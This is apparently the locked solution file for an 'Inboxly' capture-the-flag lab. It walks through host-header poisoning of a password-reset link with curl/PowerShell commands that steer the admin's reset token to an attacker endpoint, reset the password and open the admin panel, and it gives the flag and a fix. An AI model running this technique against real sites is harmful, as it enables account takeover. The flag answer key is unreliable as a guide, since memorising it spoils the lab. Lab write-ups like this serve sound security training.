# Inboxly — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution inboxly`.

Start with `bountylab start inboxly` and open `http://127.0.0.1:18095`.

---

## 1. `host-header-reset-poisoning` (critical, CWE-640, 600 points)

**Root cause:** the reset link is
`http://${req.headers['x-forwarded-host'] || req.headers.host}/reset?token=…`
and the admin's mail client opens it. An attacker who controls that header
controls where the admin's token is sent.

1. Trigger a reset for the admin, poisoning the host with a path:

```powershell
curl.exe -s -X POST http://127.0.0.1:18095/api/forgot -H "Content-Type: application/json" -H "X-Forwarded-Host: 127.0.0.1:8080/leak" -d "{\"email\":\"admin@inboxly.test\"}"
```

The mail link becomes `http://127.0.0.1:8080/leak/reset?token=…` (the port the app listens on *inside* the container - see docker-compose.yml; the admin bot runs in there).

2. The admin clicks it (about a second later); the attacker page records
   the token:

```powershell
Start-Sleep -Seconds 2
curl.exe -s http://127.0.0.1:18095/leak/tokens
```

3. Take over the admin account with that token:

```powershell
$token = (curl.exe -s http://127.0.0.1:18095/leak/tokens | ConvertFrom-Json).tokens[-1]
curl.exe -s -X POST http://127.0.0.1:18095/api/reset -H "Content-Type: application/json" -d "{\"token\":\"$token\",\"password\":\"Pwned#2026\"}"
$admin = (curl.exe -s -X POST http://127.0.0.1:18095/api/login -H "Content-Type: application/json" -d "{\"email\":\"admin@inboxly.test\",\"password\":\"Pwned#2026\"}" | ConvertFrom-Json).token
curl.exe -s http://127.0.0.1:18095/api/admin/panel -H "Authorization: Bearer $admin"
```

```
FLAG{h0st_h34d3r_p01s0ns_th3_r3s3t_l1nk}
```

**Fix:** never use the Host header for links: configure a canonical base URL.
Also make reset tokens single-use and short-lived, and bind them to the user.

---

## Flags

Submit with `bountylab submit inboxly <flag>`.
